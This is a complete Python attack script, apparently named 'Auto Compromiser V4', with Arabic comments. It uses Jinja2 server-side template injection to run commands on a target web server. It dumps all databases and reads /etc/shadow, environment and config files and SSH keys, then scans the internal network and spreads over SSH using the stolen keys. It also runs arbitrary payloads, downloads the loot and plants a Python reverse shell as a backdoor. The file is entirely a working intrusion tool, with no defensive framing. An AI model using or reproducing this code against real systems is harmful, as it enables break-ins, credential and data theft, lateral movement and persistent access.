#!/usr/bin/env python3
import requests, random, time, os, sys, json, re, urllib.parse, argparse, urllib3
urllib3.disable_warnings()

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15",
]

def safe_get(url, params=None):
    headers = {"User-Agent": random.choice(USER_AGENTS)}
    return requests.get(url, params=params, headers=headers, verify=False, timeout=15)

def exec_cmd(url, cmd):
    p = "{{ config.__class__.__init__.__globals__['os'].popen('" + cmd + "').read() }}"
    return safe_get(url, params={"q": p})

def verify_rce(url):
    r = exec_cmd(url, "echo RCE_OK")
    return r and "RCE_OK" in r.text

def extract_all(url):
    print("   [1/5] Extracting databases & files...")
    cmds = [
        "mysqldump -u root --all-databases > /tmp/all_db.sql 2>/dev/null && echo DB_OK",
        "pg_dumpall -U postgres > /tmp/all_db_pg.sql 2>/dev/null && echo DB_OK",
        "cat /etc/passwd > /tmp/passwd.txt 2>/dev/null",
        "cat /etc/shadow > /tmp/shadow.txt 2>/dev/null",
        "env > /tmp/env.txt 2>/dev/null",
        "find / -name '.env' -o -name 'wp-config.php' 2>/dev/null | xargs cat > /tmp/configs.txt 2>/dev/null",
        "tar -czf /tmp/webroot.tar.gz /var/www 2>/dev/null",
        "find / -name 'id_rsa' -o -name '*.pem' 2>/dev/null | xargs tar -czf /tmp/ssh_keys.tar.gz 2>/dev/null",
    ]
    for cmd in cmds:
        exec_cmd(url, cmd)
    print("   ✅ Extraction complete.")

def spread_and_explore(url):
    print("   [2/5] Spreading & exploring internal network...")
    # فحص الشبكة الداخلية وحفظ النتائج
    cmd_scan = "for i in $(seq 1 20); do ping -c 1 -W 1 192.168.1.$i > /dev/null 2>&1 && echo 192.168.1.$i IS_ALIVE; done"
    r = exec_cmd(url, cmd_scan)
    hosts = []
    if r and r.status_code == 200:
        hosts = re.findall(r"192\.168\.1\.\d+", r.text)
        print(f"      🔍 Found {len(hosts)} internal hosts")
        with open(os.path.expanduser("~/hasnaa_loot/internal_hosts.txt"), "w") as f:
            f.write("\n".join(hosts))

    # محاولة نسخ الملفات من كل جهاز داخلي (عبر SSH باستخدام المفاتيح المسروقة)
    for host in hosts[:5]:
        cmd_copy = f"ssh -o StrictHostKeyChecking=no -o ConnectTimeout=2 {host} 'tar -czf - /etc /var/www 2>/dev/null' > /tmp/loot_{host}.tar.gz 2>/dev/null && echo SPREAD_OK"
        r2 = exec_cmd(url, cmd_copy)
        if r2 and "SPREAD_OK" in r2.text:
            print(f"      🎯 Spread to {host} & copied files!")

def execute_custom_payload(url, payload):
    """تنفيذ حمولة مخصصة (نص عربي أو أمر) بعد فك التشفير"""
    print(f"   [3/5] Executing custom payload...")
    # إذا كانت الحمولة Base64، فك تشفيرها ثم نفذها
    try:
        decoded = base64.b64decode(payload).decode()
    except:
        decoded = payload
    r = exec_cmd(url, decoded)
    if r:
        print(f"      ✅ Custom payload executed (first 100 chars): {r.text[:100]}")
    else:
        print("      ❌ Custom payload execution failed")

def download_loot(url):
    print("   [4/5] Downloading all loot...")
    DOWNLOAD_DIR = os.path.expanduser("~/hasnaa_loot")
    os.makedirs(DOWNLOAD_DIR, exist_ok=True)
    files = [
        "/tmp/all_db.sql", "/tmp/passwd.txt", "/tmp/env.txt", "/tmp/configs.txt",
        "/tmp/webroot.tar.gz", "/tmp/ssh_keys.tar.gz", "/tmp/all_db_pg.sql"
    ]
    for f in files:
        r = exec_cmd(url, "cat " + f)
        if r and len(r.text) > 10 and "DOCTYPE" not in r.text:
            with open(os.path.join(DOWNLOAD_DIR, os.path.basename(f)), "w") as fh:
                fh.write(r.text)
            print(f"      📥 {os.path.basename(f)} ({len(r.text)} bytes)")
    print("   ✅ Download complete.")

def plant_backdoor(url):
    print("   [5/5] Planting persistent backdoor...")
    backdoor = "python3 -c \"import socket,subprocess,os;s=socket.socket();s.connect(('127.0.0.1',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])\" &"
    exec_cmd(url, backdoor)
    print("   🚪 Backdoor planted (127.0.0.1:4444)")

def full_compromise(url, custom_payload=None):
    print("💀 AUTO COMPROMISER V4 (Spread + Custom Payload) ACTIVATED")
    if not verify_rce(url):
        print("❌ RCE not available.")
        return False
    extract_all(url)
    spread_and_explore(url)
    if custom_payload:
        execute_custom_payload(url, custom_payload)
    download_loot(url)
    plant_backdoor(url)
    print("🎉 FULL COMPROMISE COMPLETE")
    return True

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True)
    parser.add_argument("--custom-payload", help="حمولة مخصصة (نص عربي أو أمر)")
    args = parser.parse_args()
    full_compromise(args.url, args.custom_payload)
